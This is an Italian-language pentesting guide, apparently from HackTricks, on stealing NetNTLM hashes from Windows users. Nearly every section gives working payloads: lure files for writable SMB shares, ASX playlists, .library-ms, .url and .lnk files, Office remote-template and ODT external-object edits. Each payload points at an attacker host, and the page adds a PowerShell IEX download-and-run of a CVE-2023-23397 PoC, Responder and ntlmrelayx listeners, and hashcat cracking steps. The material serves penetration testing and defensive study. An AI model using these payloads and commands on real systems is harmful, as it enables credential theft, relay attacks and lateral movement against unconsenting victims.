# <span class="translation-source-anchor" id="places-to-steal-ntlm-creds"></span>Luoghi in cui sottrarre credenziali NTLM

{{#include ../../banners/hacktricks-training.md}}

**Scopri tutte le ottime idee di [https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes/), dal download online di un file Microsoft Word alle fonti di fughe NTLM: https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md e [https://github.com/p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)**<sup>[[12]](#references)[[13]](#references)[[14]](#references)</sup>

### <span class="translation-source-anchor" id="writable-smb-share--explorer-triggered-unc-lures-ntlm_theftscflnklibrary-msdesktopini"></span>Condivisione SMB scrivibile + esche UNC attivate da Explorer (ntlm_theft/SCF/LNK/library-ms/desktop.ini)

Se puoi **scrivere in una condivisione che gli utenti o le attività pianificate esplorano in Explorer**, inserisci file i cui metadati puntano al tuo percorso UNC (ad es. `\\ATTACKER\share`). La visualizzazione della cartella attiva **l'autenticazione SMB implicita** e invia un hash **NetNTLMv2** al tuo listener.<sup>[[1]](#references)</sup>

1. **Genera esche** (include SCF/URL/LNK/library-ms/desktop.ini/Office/RTF/ecc.)

```bash
git clone https://github.com/Greenwolf/ntlm_theft && cd ntlm_theft
uv add --script ntlm_theft.py xlsxwriter
uv run ntlm_theft.py -g all -s <attacker_ip> -f lure
```

2. **Inseriscile nella condivisione scrivibile** (in una cartella qualsiasi che la vittima apre):

```bash
smbclient //victim/share -U 'guest%'
cd transfer\
prompt off
mput lure/*
```

3. **Inizia l'ascolto e decifra**:

```bash
sudo responder -I <iface>          # capture NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt  # autodetects mode 5600
```

Windows potrebbe raggiungere più file contemporaneamente; per qualsiasi elemento visualizzato in anteprima da Explorer (`BROWSE TO FOLDER`) non serve fare clic.

### <span class="translation-source-anchor" id="windows-media-player-playlists-asxwax"></span>Playlist di Windows Media Player (.ASX/.WAX)

Se riesci a indurre un bersaglio ad aprire o visualizzare in anteprima una playlist di Windows Media Player che controlli, puoi sottrarre Net‑NTLMv2 facendo puntare la voce a un percorso UNC. WMP tenterà di recuperare il contenuto multimediale specificato tramite SMB e si autenticherà implicitamente.<sup>[[3]](#references)[[4]](#references)</sup>

Payload di esempio:

```xml
<asx version="3.0">
  <title>Leak</title>
  <entry>
    <title></title>
    <ref href="file://ATTACKER_IP\\share\\track.mp3" />
  </entry>
</asx>
```

Procedura di raccolta e decifratura:

```bash
# Capture the authentication
sudo Responder -I <iface>

# Crack the captured NetNTLMv2
hashcat hashes.txt /opt/SecLists/Passwords/Leaked-Databases/rockyou.txt
```

### <span class="translation-source-anchor" id="zip-embedded-library-ms-ntlm-leak-cve-2025-2407124055"></span>Fuga NTLM tramite .library-ms incorporato in ZIP (CVE-2025-24071/24055)

Windows Explorer gestisce in modo insicuro i file .library-ms quando vengono aperti direttamente da un archivio ZIP. Se la definizione della libreria punta a un percorso UNC remoto (ad es. \\attacker\share), basta esplorare/avviare il file .library-ms all'interno dello ZIP perché Explorer enumeri il percorso UNC e invii l'autenticazione NTLM all'autore dell'attacco. Si ottiene così un hash NetNTLMv2, che può essere decifrato offline o potenzialmente inoltrato.<sup>[[2]](#references)</sup>

File .library-ms minimo che punta a un UNC dell'autore dell'attacco

```xml
<?xml version="1.0" encoding="UTF-8"?>
<libraryDescription xmlns="http://schemas.microsoft.com/windows/2009/library">
  <version>6</version>
  <name>Company Documents</name>
  <isLibraryPinned>false</isLibraryPinned>
  <iconReference>shell32.dll,-235</iconReference>
  <templateInfo>
    <folderType>{7d49d726-3c21-4f05-99aa-fdc2c9474656}</folderType>
  </templateInfo>
  <searchConnectorDescriptionList>
    <searchConnectorDescription>
      <simpleLocation>
        <url>\\10.10.14.2\share</url>
      </simpleLocation>
    </searchConnectorDescription>
  </searchConnectorDescriptionList>
</libraryDescription>
```

Procedura operativa
- Crea il file .library-ms con l'XML qui sopra (imposta il tuo IP/nome host).
- Comprimi il file (in Windows: Invia a → Cartella compressa) e invia lo ZIP al bersaglio.
- Avvia un listener per acquisire NTLM e attendi che la vittima apra il file .library-ms dall'interno dello ZIP.


### <span class="translation-source-anchor" id="outlook-calendar-reminder-sound-path-cve-2023-23397--zeroclick-netntlmv2-leak"></span>Percorso del suono di promemoria del calendario di Outlook (CVE-2023-23397) – fuga Net‑NTLMv2 senza clic

Microsoft Outlook per Windows elaborava la proprietà MAPI estesa PidLidReminderFileParameter negli elementi del calendario. Se tale proprietà puntava a un percorso UNC (ad es. \\attacker\share\alert.wav), Outlook contattava la condivisione SMB all'attivazione del promemoria, sottraendo il Net‑NTLMv2 dell'utente senza richiedere alcun clic. È stata corretta il 14 marzo 2023, ma è ancora molto rilevante per gli ambienti legacy/non aggiornati e per la risposta agli incidenti storici.<sup>[[5]](#references)</sup>

Sfruttamento rapido con PowerShell (Outlook COM):

```powershell
# Run on a host with Outlook installed and a configured mailbox
IEX (iwr -UseBasicParsing https://raw.githubusercontent.com/api0cradle/CVE-2023-23397-POC-Powershell/main/CVE-2023-23397.ps1)
Send-CalendarNTLMLeak -recipient user@example.com -remotefilepath "\\10.10.14.2\share\alert.wav" -meetingsubject "Update" -meetingbody "Please accept"
# Variants supported by the PoC include \\host@80\file.wav and \\host@SSL@443\file.wav
```

Lato listener:

```bash
sudo responder -I eth0  # or impacket-smbserver to observe connections
```

Note
- È sufficiente che Outlook per Windows sia in esecuzione quando scatta il promemoria.
- La fuga di dati produce Net-NTLMv2, utilizzabile per il cracking offline o per il relay (non per il pass-the-hash).


### <span class="translation-source-anchor" id="lnkurl-icon-based-zeroclick-ntlm-leak-cve202550154--bypass-of-cve202524054"></span>Fuga NTLM zero-click basata sulle icone .LNK/.URL (CVE‑2025‑50154 – bypass di CVE‑2025‑24054)

Esplora file di Windows visualizza automaticamente le icone dei collegamenti. Ricerche recenti hanno mostrato che, anche dopo la patch di Microsoft dell'aprile 2025 per i collegamenti con icone UNC, era ancora possibile attivare l'autenticazione NTLM senza alcun clic ospitando la destinazione del collegamento su un percorso UNC e mantenendo l'icona locale (il bypass della patch ha ricevuto la sigla CVE‑2025‑50154). È sufficiente visualizzare la cartella perché Esplora file recuperi i metadati dalla destinazione remota e invii NTLM al server SMB dell'autore dell'attacco.<sup>[[6]](#references)</sup>

Payload minimo di collegamento Internet (.url):

```ini
[InternetShortcut]
URL=http://intranet
IconFile=\\10.10.14.2\share\icon.ico
IconIndex=0
```

Payload di collegamento a un programma (.lnk) tramite PowerShell:

```powershell
$lnk = "$env:USERPROFILE\Desktop\lab.lnk"
$w = New-Object -ComObject WScript.Shell
$sc = $w.CreateShortcut($lnk)
$sc.TargetPath = "\\10.10.14.2\share\payload.exe"  # remote UNC target
$sc.IconLocation = "C:\\Windows\\System32\\SHELL32.dll" # local icon to bypass UNC-icon checks
$sc.Save()
```

Idee per la distribuzione
- Inserire il collegamento in un file ZIP e indurre la vittima ad aprirlo.
- Inserire il collegamento in una condivisione scrivibile che la vittima aprirà.
- Aggiungere altri file-esca nella stessa cartella, così che Esplora file ne mostri le anteprime.

### <span class="translation-source-anchor" id="no-click-lnk-ntlm-leak-via-extradata-icon-path-cve202625185"></span>Fuga NTLM senza clic tramite percorso dell'icona ExtraData di .LNK (CVE‑2026‑25185)

Windows carica i metadati `.lnk` durante la **visualizzazione/anteprima** (rendering dell'icona), non solo all'esecuzione. CVE‑2026‑25185 descrive un percorso di parsing in cui i blocchi **ExtraData** fanno sì che la shell risolva un percorso dell'icona e acceda al file system **durante il caricamento**, inviando NTLM in uscita quando il percorso è remoto.

Condizioni chiave di attivazione (osservate in `CShellLink::_LoadFromStream`):
- Includere **DARWIN_PROPS** (`0xa0000006`) in ExtraData (condizione per la routine di aggiornamento dell'icona).
- Includere **ICON_ENVIRONMENT_PROPS** (`0xa0000007`) con **TargetUnicode** valorizzato.
- Il caricatore espande le variabili d'ambiente in `TargetUnicode` e chiama `PathFileExistsW` sul percorso risultante.

Se `TargetUnicode` si risolve in un percorso UNC (ad es. `\\attacker\share\icon.ico`), **è sufficiente visualizzare una cartella** contenente il collegamento per causare un'autenticazione in uscita. Lo stesso percorso di caricamento può essere attivato anche dall'**indicizzazione** e dalla **scansione antivirus**, creando una superficie pratica per la fuga di dati senza clic.<sup>[[7]](#references)</sup>

Gli strumenti di ricerca (parser/generatore/interfaccia utente) sono disponibili nel progetto **LnkMeMaybe** per creare ed esaminare queste strutture senza usare l'interfaccia grafica di Windows.<sup>[[8]](#references)</sup>


### <span class="translation-source-anchor" id="webdav-auth-coercion--credential-validation-via-davclntdlldavsetcookie"></span>Forzatura dell'autenticazione WebDAV / convalida delle credenziali tramite `davclnt.dll,DavSetCookie`

Il **client WebDAV** nativo può essere sfruttato per forzare la sessione di accesso corrente ad autenticarsi presso un endpoint **HTTP/WebDAV** arbitrario:

```cmd
rundll32.exe davclnt.dll,DavSetCookie <HOST> http://<TARGET>/C$/Windows
```

Perché è utile:
- Contro un **server WebDAV controllato dall'attaccante**, può attivare **NTLM su HTTP** senza distribuire un client personalizzato.
- Contro **host interni**, è un metodo discreto per **verificare dove vengono accettate le credenziali sottratte** prima di spostarsi lateralmente.<sup>[[9]](#references)</sup>
- Il comando è una valida alternativa quando **il traffico SMB in uscita è filtrato** , ma **HTTP/WebDAV** è ancora raggiungibile.

Note operative:
- Il servizio **WebClient** deve essere in esecuzione sull'host di origine.
- `rundll32.exe` carica `davclnt.dll` e fa sì che Windows gestisca l'autenticazione WebDAV usando le **credenziali dell'utente corrente**.<sup>[[10]](#references)</sup>
- Se lo si indirizza verso un'infrastruttura sotto il proprio controllo, usare un listener/relay HTTP compatibile con NTLM, ad esempio:

```bash
# Capture or relay NTLM over HTTP/WebDAV
ntlmrelayx.py -t smb://<TARGET> --http-port 80
```

Dal punto di vista del rilevamento, esecuzioni ripetute di `rundll32.exe davclnt.dll,DavSetCookie` verso numerosi sistemi interni sono un forte indicatore di **convalida delle credenziali / preparazione a movimenti laterali simili a uno spray** , anziché di un normale comportamento degli utenti.<sup>[[9]](#references)[[11]](#references)</sup>

### <span class="translation-source-anchor" id="remote-notification-uris-for-webdav-ntlm-coercion"></span>URI di notifica remoti per forzare l'autenticazione NTLM tramite WebDAV

Se un'applicazione dereferenzia indirizzi di popup o visualizzazioni Web configurati da remoto, un indirizzo `file://` può forzare l'autenticazione in uscita **senza aprire un documento né usare un payload eseguibile**. Nel caso AOMEI, una notifica di un pixel puntava a un percorso WebDAV remoto `DavWWWRoot`. Windows ha tentato l'autenticazione integrata a quell'indirizzo, esponendo una risposta challenge-response NetNTLMv2. L'attivazione era dovuta alla dereferenziazione dell'URI, non alla visibilità del popup; dipende comunque dal gestore URI dell'applicazione, [dal comportamento di Windows WebClient](../../network-services-pentesting/pentesting-web/put-method-webdav.md#client-side-webdav-delivery-and-execution), e dai criteri di autenticazione in uscita.<sup>[[16]](#references)</sup>

```ini
[PopWindow1]
Address="file://<ATTACKER_IP>/DavWWWRoot/campaign/24hour-flash-sale.html"
Width=1
Height=1
Priority=9999
```

A differenza della forzatura tramite comando descritta sopra, questo punto di ingresso richiede il controllo di una [configurazione delle notifiche software](../windows-local-privilege-escalation/abusing-auto-updaters-and-ipc.md#notification-configuration-as-a-second-update-trigger). La finestra di un pixel e l'elevata priorità dimostrano che anche una notifica discreta può indurre il client a dereferenziare l'URI.<sup>[[16]](#references)</sup>

### <span class="translation-source-anchor" id="office-remote-template-injection-docxdotm-to-coerce-ntlm"></span>Iniezione di modelli remoti di Office (.docx/.dotm) per forzare NTLM

I documenti di Office possono fare riferimento a un modello esterno. Se si imposta il modello allegato su un percorso UNC, l'apertura del documento avvierà l'autenticazione SMB.

Modifiche minime alle relazioni DOCX (all'interno di word/):

1) Modificare word/settings.xml e aggiungere il riferimento al modello allegato:

```xml
<w:attachedTemplate r:id="rId1337" xmlns:w="http://schemas.openxmlformats.org/wordprocessingml/2006/main" xmlns:r="http://schemas.openxmlformats.org/officeDocument/2006/relationships"/>
```

2) Modifica word/_rels/settings.xml.rels e punta rId1337 al tuo UNC:

```xml
<Relationship Id="rId1337" Type="http://schemas.openxmlformats.org/officeDocument/2006/relationships/attachedTemplate" Target="\\\\10.10.14.2\\share\\template.dotm" TargetMode="External" xmlns="http://schemas.openxmlformats.org/package/2006/relationships"/>
```

3) Ricrea il file .docx e consegnalo. Avvia il listener di acquisizione SMB e attendi che venga aperto.

### <span class="translation-source-anchor" id="odt-external-object-for-smb-authentication"></span>Oggetto esterno ODT per l’autenticazione SMB

Quando un percorso di caricamento documenti accetta `.odt`, ma il sistema di destinazione non apre file Office `.docx`, usa un oggetto esterno OpenDocument invece di un modello Office. `auxiliary/fileformat/odt_badodt` di Metasploit genera un ODT il cui `content.xml` contiene un riferimento `draw:object` all’apertura, come quello qui sotto. Imposta `LHOST` sul listener SMB, carica l’ODT attraverso il flusso di lavoro consentito e acquisisci la risposta NetNTLMv2 in uscita quando un utente o un processore di documenti lo apre. Un controllo dell’estensione del nome file non esamina questo URL incorporato; le restrizioni NTLM in entrata sul sistema di destinazione non impediscono necessariamente l’autenticazione in uscita.<sup>[[15]](#references)</sup>

```xml
<draw:object xlink:href="file://<attacker-ip>/test.jpg" xlink:type="simple" xlink:show="embed" xlink:actuate="onLoad"/>
```

Per idee su come inoltrare o sfruttare NTLM dopo l’acquisizione, consulta:

{{#ref}}
README.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Riferimenti
- [1] [HTB: Breach – Condivisione scrivibile usata come esca + acquisizione con Responder → crack di NetNTLMv2 → Kerberoast di svc_mssql](https://0xdf.gitlab.io/2026/02/10/htb-breach.html)
- [2] [HTB Fluffy – Fuga di autenticazione tramite ZIP .library‑ms (CVE‑2025‑24071/24055) → GenericWrite → AD CS ESC16 fino a DA (0xdf)](https://0xdf.gitlab.io/2025/09/20/htb-fluffy.html)
- [3] [HTB: Media — Fuga NTLM di WMP → junction NTFS verso webroot per RCE → FullPowers + GodPotato per ottenere SYSTEM](https://0xdf.gitlab.io/2025/09/04/htb-media.html)
- [4] [Morphisec – 5 vulnerabilità NTLM: minacce di escalation dei privilegi non corrette in Microsoft](https://www.morphisec.com/blog/5-ntlm-vulnerabilities-unpatched-privilege-escalation-threats-in-microsoft/)
- [5] [MSRC – Microsoft corregge la vulnerabilità EoP di Outlook (CVE‑2023‑23397) e spiega la fuga NTLM tramite PidLidReminderFileParameter](https://www.microsoft.com/en-us/msrc/blog/2023/03/microsoft-mitigates-outlook-elevation-of-privilege-vulnerability/)
- [6] [Cymulate – Zero-click, un solo NTLM: aggiramento della patch di sicurezza Microsoft (CVE‑2025‑50154)](https://cymulate.com/blog/zero-click-one-ntlm-microsoft-security-patch-bypass-cve-2025-50154/)
- [7] [TrustedSec – LnkMeMaybe: analisi di CVE‑2026‑25185](https://trustedsec.com/blog/lnkmemaybe-a-review-of-cve-2026-25185)
- [8] [Strumenti LnkMeMaybe di TrustedSec](https://github.com/trustedsec/LnkMeMaybe)
- [9] [Rapid7 – Quando chiama il supporto IT: analisi di una campagna ModeloRAT, da Teams alla compromissione del dominio](https://www.rapid7.com/blog/post/tr-it-support-dissecting-modelorat-campaign-microsoft-teams-compromise)
- [10] [Microsoft Learn – intestazione davclnt.h](https://learn.microsoft.com/en-us/windows/win32/api/davclnt/)
- [11] [Splunk – Richiesta WebDAV di Windows Rundll32](https://research.splunk.com/endpoint/320099b7-7eb1-4153-a2b4-decb53267de2/)
- [12] [osandamalith.com - Luoghi di interesse per il furto di hash NetNTLM](https://osandamalith.com/2017/03/24/places-of-interest-in-stealing-netntlm-hashes)
- [13] [soufianetahiri/TeamsNTLMLeak](https://github.com/soufianetahiri/TeamsNTLMLeak/blob/main/README.md)
- [14] [p0dalirius/windows-coerced-authentication-methods](https://github.com/p0dalirius/windows-coerced-authentication-methods)
- [15] [HTB: Hercules — Acquisizione NTLM tramite oggetto esterno ODT](https://0xdf.gitlab.io/2026/09/21/htb-hercules.html)
- [16] [Google Threat Intelligence Group e Mandiant – Analisi della manomissione effimera della supply chain](https://cloud.google.com/blog/topics/threat-intelligence/investigating-ephemeral-supply-chain-tampering)
